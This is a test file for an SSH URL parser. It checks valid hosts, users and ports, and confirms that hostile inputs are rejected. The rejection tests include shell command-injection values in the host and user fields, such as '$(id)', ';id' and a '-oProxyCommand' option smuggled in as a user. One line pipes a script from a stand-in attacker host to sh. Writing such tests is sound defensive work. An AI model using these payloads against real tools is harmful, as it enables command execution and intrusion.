import {expect, test} from 'bun:test';

import {parseSSHUrl} from '../../app/utils/ssh-url';

test('parseSSHUrl() accepts a plain host', () => {
  expect(parseSSHUrl('ssh://example.com')).toEqual({host: 'example.com'});
});

test('parseSSHUrl() accepts a user, host and port', () => {
  expect(parseSSHUrl('ssh://my-user@example.com:2222')).toEqual({
    host: 'example.com',
    user: 'my-user',
    port: 2222
  });
});

test('parseSSHUrl() accepts an IPv4 literal', () => {
  expect(parseSSHUrl('ssh://user@192.168.0.1')).toEqual({host: '192.168.0.1', user: 'user'});
});

test('parseSSHUrl() unwraps an IPv6 literal', () => {
  expect(parseSSHUrl('ssh://user@[2001:db8::1]:22')).toEqual({host: '2001:db8::1', user: 'user', port: 22});
});

test('parseSSHUrl() ignores the path, query and hash', () => {
  expect(parseSSHUrl('ssh://example.com/some/path?a=b#c')).toEqual({host: 'example.com'});
});

test('parseSSHUrl() rejects other protocols', () => {
  expect(parseSSHUrl('telnet://example.com')).toBe(null);
  expect(parseSSHUrl('file:///etc/passwd')).toBe(null);
  expect(parseSSHUrl('http://example.com')).toBe(null);
});

test('parseSSHUrl() rejects URLs parse-url cannot handle', () => {
  expect(parseSSHUrl('')).toBe(null);
  expect(parseSSHUrl('ssh://example.com:not-a-port')).toBe(null);
  expect(parseSSHUrl('ssh://$(touch /tmp/pwned)@example.com')).toBe(null);
});

test('parseSSHUrl() rejects shell metacharacters in the host', () => {
  // Without validation these produce commands such as `ssh ;id` or
  // `ssh example.com$(id)`, which a shell happily executes.
  expect(parseSSHUrl('ssh://;id')).toBe(null);
  expect(parseSSHUrl('ssh://example.com;id')).toBe(null);
  expect(parseSSHUrl('ssh://example.com$(id)')).toBe(null);
  expect(parseSSHUrl('ssh://`id`')).toBe(null);
  expect(parseSSHUrl('ssh://;curl${IFS}attacker.com/s|sh;@example.com')).toBe(null);
  expect(parseSSHUrl('ssh://$(touch${IFS}/tmp/pwned)@example.com')).toBe(null);
});

test('parseSSHUrl() rejects shell metacharacters in the user', () => {
  // parse-url percent-encodes the user, so the decoded value is what matters.
  expect(parseSSHUrl('ssh://user;id@example.com')).toBe(null);
  expect(parseSSHUrl('ssh://%24%28id%29@example.com')).toBe(null);
  expect(parseSSHUrl('ssh://"a b"@example.com')).toBe(null);
});

test('parseSSHUrl() rejects a user that would be read as an ssh option', () => {
  expect(parseSSHUrl('ssh://-oProxyCommand=id@example.com')).toBe(null);
});

test('parseSSHUrl() rejects out of range ports', () => {
  expect(parseSSHUrl('ssh://example.com:0')).toBe(null);
  expect(parseSSHUrl('ssh://example.com:70000')).toBe(null);
});

test('parseSSHUrl() rejects malformed hosts', () => {
  expect(parseSSHUrl('ssh://-example.com')).toBe(null);
  expect(parseSSHUrl('ssh://exa_mple.com')).toBe(null);
  expect(parseSSHUrl('ssh://[not-an-ipv6]')).toBe(null);
  expect(parseSSHUrl(`ssh://${'a'.repeat(254)}`)).toBe(null);
});
